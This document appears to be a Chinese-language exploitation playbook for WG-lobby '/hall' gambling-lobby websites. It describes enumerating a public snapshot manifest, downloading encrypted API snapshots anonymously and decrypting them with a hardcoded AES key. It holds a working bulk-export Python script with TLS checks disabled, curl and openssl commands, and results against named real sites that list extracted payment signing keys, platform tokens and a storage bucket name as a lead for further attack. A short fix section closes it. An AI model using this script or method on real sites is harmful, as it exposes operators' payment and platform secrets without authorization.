# WG-lobby 系 /hall 预渲染快照池：明文清单 → 匿名取密文 → 前端密钥解密

## 1. 前置条件
- 目标为 WG-lobby / hall 系博彩大厅（前端用 /hall/api/**，站点有 /hall/ 静态目录）。
- 无需账号 / Cookie / Token，全程只读 GET。
- 本机能出网；Cloudflare 前置时偶发 `SSL: unexpected eof`，重试 1-2 次或加 `--http1.1`。
- 解密只需 openssl 或 python3 + cryptography/pycryptodome。

## 2. 原理
站点把大厅后端 API 的响应**预先渲染**成静态快照对象，按「路径 + 币种 + 语言」落盘：
```
<api-path>/currency/<CURRENCY>/language/<LANG>.json
```
快照路径清单本身以明文 JSON 公开在 `/hall/version_v2.json`（键 = API 路径，值 = `{"ts": "<epoch>"}`），
因此不需要字典就能枚举全部快照。快照 body 是 base64 密文，用前端主 JS 里硬编码的
AES-128-ECB / PKCS7 密钥 `thanks,pig4cloud`（空 IV）离线解密。

> 与 pig4cloud /fapage/sd、/cocos/config_data.json 是**同一把模板默认密钥、不同暴露面**。
> 本条专用于 /hall 清单 + 预渲染快照枚举。

## 3. 判据
1) `GET /hall/version_v2.json` → 200，JSON 对象，键形如 `/hall/api/finance/payTypeV4`。
2) 拼后缀 GET 某键 → 200 + `Content-Type: application/json` + body 为纯 base64（不以 `{` 开头）。
   典型响应头：`Content-Md5`、`X-Build: <数字>`、`Cache-Control: s-maxage=600,max-age=0,public`；
   直通 OSS 时还有 `X-Oss-Request-Id`。
3) 解密后是合法 JSON 且 `"code":1` → 成立。
4) **阴性基线很重要**：不存在的键返回 404，body 为 310B 静态壳，md5 = `efc88b8cf48643a977dee8ebee5aae3e`（跨站一致）。
   200 与 404 的差异证明 200 是真实预渲染对象，不是 SPA 的泛化兜底。

## 4. 实测数据形态（仅描述结构，不存值）

### 4a. 8t.com / siteCode 1209（task#225，finding#521）
- `/hall/version_v2.json`：200 / 8159B，143 个键（/hall/api/* 103 + active/promote/message/customer/activetask/home/certify/gameApi/payPopup/system 40）。
- 143 条枚举结果：200=50，404(310B 壳)=89，TLS-EOF=4。
- 解出的高价值对象：
  - `/hall/api/finance/payTypeV4`（1196B）：`data.sign_key`（支付通道签名密钥，**值脱敏**）、
    `payKind.charge_rate`、`paymentid`、`payplatformid`、`min_per_money`/`max_per_money`、siteCode。
  - `/hall/api/backstage/system/status`（39340B）：`data.homeGetSysInfo.token`（平台级 staticToken，**值脱敏**）、
    `financeSetting.pinNumberTypeList`（各国证件类型校验开关）、`yuebaoGetSetting`（理财日利率/年化/审计倍数）、
    `homeGetSysInfo.fingerprintJS.publicKey`、`geetestDeviceAppId`、`userVipConfig`。
  - `/hall/api/finance/certify/withdrawSettingV3`（94680B，解出 76054B）：提现银行列表与银行/账户校验规则。
  - `/hall/api/game/hall/listTryGameV2`（186328B）：游戏目录（约 1080 条）。
  - `/hall/api/active/categoryV2`、`/hall/api/active/*`：活动/首存/任务/注册开关。

### 4b. 6g.com / siteCode 1659（task#217，finding#598，X-Tag v7.5.6）——同模板的另一种字段组合
- `/hall/version_v2.json`：200 / 8214B，`Content-Md5: bLmDvuT57mi0jneFxyfO9g==`，`X-Build: 1331`，
  `X-Oss-Request-Id` 存在，明文 **144** 个键。
- 关键差异对照（**决定能不能拿到支付 key**）：

| 观测点（拼 /currency/USDT/language/en.json） | 8t.com / 1209 | 6g.com / 1659 |
|---|---|---|
| version_v2.json | 143 key / 8159B | 144 key / 8214B |
| finance/payTypeV4 | 200，解出 `sign_key` + payplatformid + 费率限额 | **404（310B 壳），无支付签名密钥** |
| backstage/system/status | 200，有 staticToken | 200 / 34712B → 26016B，有 `homeGetSysInfo.token`、fingerprintJS publicKey、geetestDeviceAppId |
| finance/certify/withdrawSettingV3 | 200 / 94680B → 76054B | 200 / 94680B → **70994B**，逐国账户正则 + 银行列表（图标域名含 OSS 桶名 `jzqn9l-1659-ppp`） |
| agent/promote/config/sensitiveData | 未记录 | 200 / 11544B → 8651B，代理佣金/实名/导出开关 |
| member/vipInfoUnLogin | 未记录 | 200 / 24940B → 18693B，VIP 晋级/返水规则 |
| game/hall/listTryGameV2 | 200 / 186328B，约 1080 条 | 200 / 147052B → 110272B，**854 条** |
| 404 静态壳 md5 | efc88b8cf48643a977dee8ebee5aae3e | 同值 |

结论：**同一套模板、不同部署，快照字段可得性不同**。必须先把 140+ 个键全部枚举完再判读，
不要因为某个站有 sign_key 就假设别的站也有；反之 1659 站虽无 sign_key，却多出代理敏感配置与 VIP 规则，
并给出存放银行图标的 OSS 桶名（可作为横向摸桶/找后台的线索）。

## 5. 复现步骤

### 5.1 取清单
```bash
curl -sS --http1.1 -A "$ARTEX_UA" https://<TARGET>/hall/version_v2.json -o version_v2.json
python3 -c "import json;print('\n'.join(json.load(open('version_v2.json'))))" | head
```

### 5.2 批量取数（串行，间隔 0.5-1s；勿并发，CF 会 RST）
```bash
#!/usr/bin/env python3
# hall_snapshot_export.py  <base_url>
# 用法: python3 hall_snapshot_export.py https://<TARGET>
import base64, json, os, sys, time, hashlib, ssl, urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://<TARGET>").rstrip("/")
SUFFIX = "/currency/USDT/language/en.json"
KEY = b"thanks,pig4cloud"
UA = os.environ.get("ARTEX_UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
OUT = "snap"
os.makedirs(OUT, exist_ok=True)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def get(url, tries=3):
    last = ""
    for _ in range(tries):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": UA, "Accept": "*/*"})
            with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
                return r.status, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()
        except Exception as e:            # TLS EOF 等，重试
            last = "%s: %s" % (type(e).__name__, e)
            time.sleep(1.5)
    return None, last.encode()

def dec(raw):
    try:
        ct = base64.b64decode(raw, validate=False)
        if len(ct) % 16:
            return None
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding
        d = Cipher(algorithms.AES(KEY), modes.ECB()).decryptor()
        pt = d.update(ct) + d.finalize()
        u = padding.PKCS7(128).unpadder()
        return u.update(pt) + u.finalize()
    except Exception:
        return None

keys = list(json.load(open("version_v2.json")).keys())
for k in keys:
    st, body = get(BASE + k + SUFFIX)
    tag = "%s %6d" % (st, len(body))
    if st == 200:
        md5 = hashlib.md5(body).hexdigest()
        pt = dec(body)
        if pt is None:
            print("%s %-55s DECRYPT-FAIL" % (tag, k))
            continue
        fn = os.path.join(OUT, k.strip("/").replace("/", "_") + ".json")
        open(fn, "wb").write(pt)
        try:
            j = json.loads(pt)
            print("%s %-55s -> %s" % (tag, k, json.dumps(j, ensure_ascii=False)[:90]))
        except Exception:
            print("%s %-55s -> (non-json %dB)" % (tag, k, len(pt)))
    else:
        print("%s %-55s (404 静态壳 md5=%s)" % (tag, k, hashlib.md5(body).hexdigest()[:12]))
    time.sleep(0.7)
```

### 5.3 单条手动解（零依赖）
```bash
curl -sS --http1.1 -A "$ARTEX_UA" \
  https://<TARGET>/hall/api/backstage/system/status/currency/USDT/language/en.json -o status.b64
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -base64 -A -in status.b64
```
Python 等价：`AES.new(b'thanks,pig4cloud', AES.MODE_ECB)` + PKCS7 unpad，输入先 base64 解码。

## 6. 常见失败原因
- **`SSL: unexpected eof` / 连接重置**：Cloudflare 边缘限速，逐条间隔 ≥0.7s、失败重试 1-2 次，必要时 `--http1.1`。
- **全部 404**：后缀不匹配。换 `/currency/<其它币种>/language/en.json`（如 BTC/ETH/TRY），
  或目标只有 `/hall/version.json`、`/hall/version_v2.json` 的某个版本。
- **padding error / bad decrypt**：key 不对。新版前端主包会把 `thanks,pig4cloud` 拆进字符串表，
  明文 grep 不到，见同库 `pig4cloud-fapage-sd-json-aes128ecb-hardcoded-key-decrypt`（id 582）
  与 `obfuscator.io-字符串数组还原-前端-aes-密钥派生还原`（id 165）。模式必须是 ECB + 空 IV。
- **body 不是纯 base64**：可能被 gzip 压缩或包成 JSON 字符串，先解压/反序列化再解。
- **拿 200 的长短做判据会误判**：同一对象随语言/币种/版本长度会变；用 md5 与 404 壳对比。
- **只盯 sign_key 会漏**：有的站 payTypeV4 是 404，但 staticToken / 提现校验规则 / 代理配置 / OSS 桶名照样能拿，价值不为零。

## 7. 影响边界（复现时如实定级）
- 快照池是**公开面预渲染缓存**，实测不含真实用户、订单、出款队列，也未泄露管理员凭据。
- `sign_key` + 平台 `staticToken` 属于支付通道/平台级敏感配置；在没有活体后端（本目标域内不存在）时
  不能直接伪造下单/回调，属"可复现的敏感配置匿名泄露"，定 medium。
- `staticToken` 属平台级"通道 key"候选，需活体后端独立验证后才谈得上进一步利用（如实标"潜在"，不要写"实锤"）。
- 不要把它写成"可提现/可改余额"，除非另有活体后端证据。
- 拿到 api_domain / 真实业务后端后应转去打业务面，而不是继续在快照上耗。

## 8. 修复建议
预渲染快照不应包含 sign_key / staticToken / 提现校验规则等敏感配置；至少按对象做字段脱敏，
或对 /hall/version_v2.json 与快照目录加鉴权。前端 AES 密钥随 JS 下发即公开，不能当安全边界。
